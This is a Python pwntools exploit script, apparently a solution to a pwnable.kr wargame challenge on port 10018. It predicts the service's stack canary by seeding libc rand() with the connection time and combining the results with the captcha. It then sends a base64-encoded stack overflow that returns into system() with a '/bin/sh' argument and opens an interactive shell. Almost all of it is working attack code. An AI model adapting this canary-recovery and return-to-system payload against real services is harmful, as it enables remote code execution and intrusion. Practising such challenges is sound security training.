from pwn import *
import time
import ctypes
import base64
import struct
import re

libc = ctypes.CDLL("libc.so.6")

t0 = int(time.time()) # time before establishing the connection

# establish the connection and get captcha
r = remote("pwnable.kr",10018)
banner = r.recvregex(rb'captcha : (-?\d+)\n')
captcha_value = int(re.search(rb'(-?\d+)\n',banner).group(1))
t1 = int(time.time()) # time after receiving banner
print(banner)
print(f"Captcha value: {captcha_value}")

print(f"Before time: {t0}")
print(f"After time: {t1}")

# first let's try with t0. if not work then we will try all candidates
libc.srand.argtypes = [ctypes.c_uint]
libc.srand.restype = None
libc.rand.argtypes = []
libc.rand.restype = ctypes.c_int

libc.srand(t0)
buffer = []
for i in range(8):
    buffer.append(ctypes.c_int32(libc.rand()).value)

# just to see all the values
for i in range(8):
    print(f"Buffer element {i}: {buffer[i]}")

# calculate canary value
# captcha =  buffer[1]+buffer[5]+buffer[2]-buffer[3]+buffer[7]+canary+buffer[4]-buffer[6]
# canary = captcha - buffer[1]-buffer[5]-buffer[2]+buffer[3]-buffer[7]-buffer[4]+buffer[6]
canary = ctypes.c_int(captcha_value - buffer[1]-buffer[5]-buffer[2]+buffer[3]-buffer[7]-buffer[4]+buffer[6]).value
print(f"Calculated canary value: {canary}")

# decoded value of our input should do this:
# fill up 512 bytes from ebp-0x20c to ebp-0xc
# place the canary after that at ebp-0xc
# place some 12 bytes to reach ebp+0x4
# place system() call memory address there
# place a fake return address at ebp+0x8 (only necessary if we jumping directly at plt stub instead of system call instruction)
# place the pointer to our command at ebp+0xc.system() will take that as argument
command_string = b"/bin/sh\x00"
#command_string_address = 0xf6fff58c # I got from gdb by inspecting ebp-0x20c
command_string_address = 0x804b3b0 # look below the calculation
system_call_address= 0x8048880
payload = b'A'*(512) + struct.pack("<i",canary) + b'B'*12 + struct.pack("<I",system_call_address) + b'C'*4 + struct.pack("<I",command_string_address)
encoded_payload = base64.b64encode(payload) # (total 540/3)*4=720 bytes
final_payload = encoded_payload+command_string
#so right now our command string sitting at    0x804b0e0+720= 0x804b3b0

r.send(str(captcha_value).encode()+b'\n')
authentication_msg = r.recvuntil(b"paste me!", timeout=3)
print(f"Authentication message: {authentication_msg}")
if b"Welcome!" in authentication_msg:
    print(f"Sending the final payload: {final_payload}")
    r.send(final_payload+b'\n')
    r.interactive()
else:
    print(f"captcha was wrong :( ")    
